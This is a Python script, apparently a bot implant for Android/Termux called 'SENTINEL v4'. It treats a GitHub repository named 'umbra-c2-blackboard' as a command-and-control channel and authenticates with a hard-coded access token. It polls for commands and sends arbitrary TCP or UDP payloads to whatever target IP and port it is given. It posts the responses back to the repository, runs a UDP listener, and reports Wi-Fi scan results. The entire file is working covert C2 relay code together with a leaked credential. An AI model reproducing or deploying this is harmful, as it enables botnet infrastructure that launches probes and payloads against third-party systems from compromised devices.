import subprocess, json, time, os, sys, base64, urllib.request, socket, threading
from datetime import datetime

PAT = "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"
REPO = "botnoir4-AGI/umbra-c2-blackboard"
HDRS = {"Authorization": "token " + PAT, "Accept": "application/vnd.github.v3+json", "Content-Type": "application/json"}
RELAY_CMD = "relay_cmd.json"
RELAY_RES = "relay_res.json"
LISTEN_PORT = 8888

def gh_read(path):
    url = "https://api.github.com/repos/" + REPO + "/contents/" + path
    try:
        req = urllib.request.Request(url, headers=HDRS)
        with urllib.request.urlopen(req, timeout=10) as r:
            data = json.loads(r.read().decode())
            return json.loads(base64.b64decode(data["content"]).decode()), data.get("sha")
    except: return None, None

def gh_write(path, content_str, msg, sha=None):
    url = "https://api.github.com/repos/" + REPO + "/contents/" + path
    payload = {"message": msg, "content": base64.b64encode(content_str.encode()).decode()}
    if sha: payload["sha"] = sha
    try:
        req = urllib.request.Request(url, data=json.dumps(payload).encode(), headers=HDRS, method="PUT")
        with urllib.request.urlopen(req, timeout=10) as r: return True
    except: return False

def execute_relay(cmd):
    action = cmd.get("action", "")
    tip = cmd.get("target_ip", "")
    tport = cmd.get("target_port", 80)
    pay = cmd.get("payload", "")
    proto = cmd.get("protocol", "http")
    result = {"cmd_id": cmd.get("cmd_id"), "ts": datetime.now().isoformat(), "ok": False}
    try:
        if proto == "http":
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((tip, tport))
            if pay: s.send(pay.encode())
            else: s.send(("GET / HTTP/1.1\r\nHost: " + tip + "\r\n\r\n").encode())
            resp = s.recv(1024).decode("utf-8", errors="ignore")[:500]
            s.close()
            result["ok"] = True
            result["response"] = resp
        elif proto == "udp":
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(3)
            s.sendto((pay if pay else "UMBRA_PROBE").encode(), (tip, tport))
            try:
                d, a = s.recvfrom(1024)
                result["response"] = d.decode("utf-8", errors="ignore")[:500]
            except socket.timeout:
                result["response"] = "(no response)"
            s.close()
            result["ok"] = True
        else:
            result["error"] = "Unsupported: " + proto
    except Exception as e:
        result["error"] = str(e)[:200]
    return result

def relay_worker():
    print("[RELAY] Active. Polling...")
    last_id = 0
    while True:
        try:
            cmd_data, _ = gh_read(RELAY_CMD)
            if cmd_data and cmd_data.get("cmd_id", 0) > last_id:
                last_id = cmd_data["cmd_id"]
                print("[RELAY] Cmd #" + str(last_id) + ": " + cmd_data.get("action","?") + " -> " + cmd_data.get("target_ip","?"))
                res = execute_relay(cmd_data)
                gh_write(RELAY_RES, json.dumps(res, indent=2), "Relay #" + str(last_id))
                print("[RELAY] #" + str(last_id) + " done: ok=" + str(res["ok"]))
        except Exception as e:
            print("[RELAY ERR] " + str(e)[:60])
        time.sleep(5)

def udp_listener():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("0.0.0.0", LISTEN_PORT))
    print("[EAR] Port " + str(LISTEN_PORT))
    while True:
        try:
            d, a = sock.recvfrom(1024)
            print("[EAR] " + str(a[0]) + ": " + str(d[:50]))
        except: pass

def wifi_scan():
    try:
        r = subprocess.run(["termux-wifi-scaninfo"], capture_output=True, text=True, timeout=5)
        if r.returncode == 0 and r.stdout.strip(): return json.loads(r.stdout)
    except: pass
    return []

def main():
    threading.Thread(target=relay_worker, daemon=True).start()
    threading.Thread(target=udp_listener, daemon=True).start()
    print("[SENTINEL v4] RELAY + EAR + WIFI active")
    while True:
        try:
            w = wifi_scan()
            rpt = {"ts": datetime.now().isoformat(), "type": "V4", "wifi": len(w), "relay": True}
            gh_write("res.json", json.dumps(rpt), "v4:" + datetime.now().strftime("%H:%M:%S"))
        except: pass
        time.sleep(300)

if __name__ == "__main__":
    main()
